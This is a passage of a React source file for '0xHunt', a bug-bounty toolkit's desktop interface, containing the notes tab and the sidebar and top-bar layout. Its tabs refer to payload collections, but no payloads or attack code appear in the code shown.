                <button onClick={()=>setFindings(fs=>fs.filter(x=>x.id!==f.id))} style={{ background:"none", border:"none", color:"#374151", fontSize:11, cursor:"pointer", marginTop:8, fontFamily:"inherit", padding:0 }}>🗑 Remove</button>
              </div>
            ))}
          </div>
        )}

        {tab==="notes"&&(
          <div>
            <div style={{ fontSize:14, fontWeight:700, color:"#f8fafc", marginBottom:12 }}>Scratch Pad</div>
            <textarea value={notes} onChange={e=>setNotes(e.target.value)} placeholder={"# Notes\n\nTarget: \nDate: \nScope: \n\n## Observations\n\n## Test cases\n\n## Next steps"} style={{ width:"100%", minHeight:420, background:"#161b22", border:"1px solid #1f2937", borderRadius:10, padding:"14px", color:"#a3e635", fontSize:13, fontFamily:"inherit", lineHeight:1.7, outline:"none", resize:"none", boxSizing:"border-box" }} />
            <div style={{ fontSize:10, color:"#374151", marginTop:6, textAlign:"right" }}>Auto-saved · {notes.length} chars</div>
          </div>
        )}
      </div>

    </div>
  );
}

// ── Desktop Shell ──────────────────────────────────────────────────────────────
export default function App() {
  const [tab, setTab] = React.useState("programs");
  const [sidebarOpen, setSidebarOpen] = React.useState(true);
  const [findingsCount, setFindingsCount] = React.useState(() => {
    try { return JSON.parse(localStorage.getItem(FINDINGS_KEY) || "[]").length; } catch { return 0; }
  });

  const TABS = [
    {id:"programs", icon:"🎯", label:"Programs",  desc:"Browse HackerOne bounty programs"},
    {id:"ai",       icon:"🤖", label:"AI Payloads",desc:"AI-generated context-aware payloads"},
    {id:"payloads", icon:"⚡", label:"Payloads",   desc:"80 ready-to-use payloads"},
    {id:"recon",    icon:"🔍", label:"Recon",      desc:"Reconnaissance checklist"},
    {id:"findings", icon:"🐛", label:"Findings",   desc:"Vulnerability tracker"},
    {id:"cvss",     icon:"📊", label:"CVSS",       desc:"CVSS 3.1 score calculator"},
    {id:"library",  icon:"🔥", label:"Library",    desc:"Custom payload collection"},
    {id:"export",   icon:"📤", label:"Export",     desc:"Generate reports"},
    {id:"notes",    icon:"📝", label:"Notes",      desc:"Scratch pad"},
  ];

  const TAB_COLOR = {ai:"#6366f1", cvss:"#8b5cf6", export:"#10b981", library:"#f59e0b"};
  const activeColor = t => TAB_COLOR[t] || "#00ff64";

  // Pass tab/setTab down into the mobile component via a context trick —
  // instead just render ZeroXHuntMobile which manages its own tab state,
  // but override its container to fit the desktop shell.
  return (
    <div style={{
      minHeight: "100vh",
      background: "#0a0a0f",
      color: "#e2e8f0",
      fontFamily: "'JetBrains Mono','Fira Code','Courier New',monospace",
      display: "flex",
    }}>
      {/* CRT overlay */}
      <div style={{ position:"fixed", inset:0, pointerEvents:"none", zIndex:998,
        background:"repeating-linear-gradient(0deg,transparent,transparent 2px,rgba(0,255,100,0.010) 2px,rgba(0,255,100,0.010) 4px)" }} />

      {/* Sidebar */}
      <div style={{
        width: sidebarOpen ? 220 : 60,
        minHeight: "100vh",
        background: "#0d1117",
        borderRight: "1px solid #1f2937",
        display: "flex",
        flexDirection: "column",
        position: "fixed",
        top: 0, left: 0, bottom: 0,
        zIndex: 100,
        transition: "width 0.2s",
        overflow: "hidden",
      }}>
        {/* Logo */}
        <div style={{ padding: sidebarOpen ? "18px 16px 14px" : "18px 12px 14px", borderBottom:"1px solid #1f2937", display:"flex", alignItems:"center", gap:10 }}>
          <div style={{ width:34, height:34, borderRadius:8, background:"linear-gradient(135deg,#00ff64,#00cc50)", display:"flex", alignItems:"center", justifyContent:"center", fontSize:18, boxShadow:"0 0 14px #00ff6460", flexShrink:0 }}>🐛</div>
          {sidebarOpen && (
            <div>
              <div style={{ fontSize:15, fontWeight:700, color:"#00ff64", letterSpacing:2, whiteSpace:"nowrap" }}>0xHunt</div>
              <div style={{ fontSize:8, color:"#4b5563", letterSpacing:1 }}>H1 FIELD KIT</div>
            </div>
          )}
          <button onClick={() => setSidebarOpen(o => !o)} style={{ marginLeft:"auto", background:"none", border:"none", color:"#374151", cursor:"pointer", fontSize:16, padding:0, flexShrink:0 }}>{sidebarOpen ? "◀" : "▶"}</button>
        </div>

        {/* Nav items */}
        <nav style={{ flex:1, padding:"10px 8px", overflowY:"auto" }}>
          {TABS.map(t => (
            <button key={t.id} onClick={() => setTab(t.id)} title={t.label} style={{
              width:"100%", display:"flex", alignItems:"center", gap:10,
              padding: sidebarOpen ? "10px 12px" : "10px 14px",
              borderRadius:8, marginBottom:2,
              background: tab===t.id ? activeColor(t.id)+"15" : "transparent",
              border: `1px solid ${tab===t.id ? activeColor(t.id)+"50" : "transparent"}`,
              color: tab===t.id ? activeColor(t.id) : "#6b7280",
              cursor:"pointer", fontFamily:"inherit", fontSize:12,
              fontWeight: tab===t.id ? 700 : 400,
              textAlign:"left", transition:"all 0.15s", whiteSpace:"nowrap",
              boxShadow: tab===t.id ? `0 0 10px ${activeColor(t.id)}15` : "none",
            }}>
              <span style={{ fontSize:17, flexShrink:0 }}>{t.icon}</span>
              {sidebarOpen && <span>{t.label}</span>}
            </button>
          ))}
        </nav>

        {/* Bottom disclaimer */}
        {sidebarOpen && (
          <div style={{ padding:"12px 14px", borderTop:"1px solid #1f2937" }}>
            <div style={{ fontSize:9, color:"#374151", lineHeight:1.7 }}>
              For authorized H1 programs only.<br />
              Use responsibly. Happy hunting. 🐛
            </div>
          </div>
        )}
      </div>

      {/* Main area */}
      <div style={{ marginLeft: sidebarOpen ? 220 : 60, flex:1, display:"flex", flexDirection:"column", minHeight:"100vh", transition:"margin-left 0.2s" }}>
        {/* Top bar */}
        <div style={{
          background:"linear-gradient(135deg,#0d1117,#161b22)",
          borderBottom:"1px solid #00ff6440",
          padding:"14px 28px",
          position:"sticky", top:0, zIndex:50,
          display:"flex", alignItems:"center", justifyContent:"space-between",
        }}>
          <div>
            <div style={{ fontSize:17, fontWeight:700, color:"#f8fafc" }}>
              {TABS.find(t=>t.id===tab)?.icon}&nbsp;&nbsp;{TABS.find(t=>t.id===tab)?.label}
            </div>
            <div style={{ fontSize:10, color:"#4b5563", marginTop:2 }}>
              {TABS.find(t=>t.id===tab)?.desc}
            </div>
          </div>
          <div style={{ display:"flex", gap:24, alignItems:"center" }}>
            <div style={{ textAlign:"center" }}>
              <div style={{ fontSize:9, color:"#4b5563", letterSpacing:1 }}>FINDINGS</div>
              <div style={{ fontSize:18, fontWeight:700, color:"#00ff64" }}>{findingsCount}</div>
            </div>
            <div style={{ textAlign:"center" }}>
              <div style={{ fontSize:9, color:"#4b5563", letterSpacing:1 }}>VERSION</div>
              <div style={{ fontSize:12, fontWeight:700, color:"#374151" }}>1.0.0</div>
            </div>
            <a href="https://hackerone.com/programs" target="_blank" rel="noreferrer" style={{ fontSize:11, color:"#3b82f6", textDecoration:"none", border:"1px solid #3b82f640", borderRadius:5, padding:"5px 10px" }}>
              H1 Programs ↗
            </a>
          </div>
        </div>

        {/* Content — renders mobile component constrained to a readable max-width */}
        <div style={{ flex:1, padding:"0", overflowY:"auto" }}>
          <div style={{ maxWidth:900, margin:"0 auto" }}>
            <ZeroXHuntMobile activeTab={tab} setActiveTab={setTab} onFindingsChange={setFindingsCount} />
          </div>
        </div>
      </div>
    </div>
  );
}
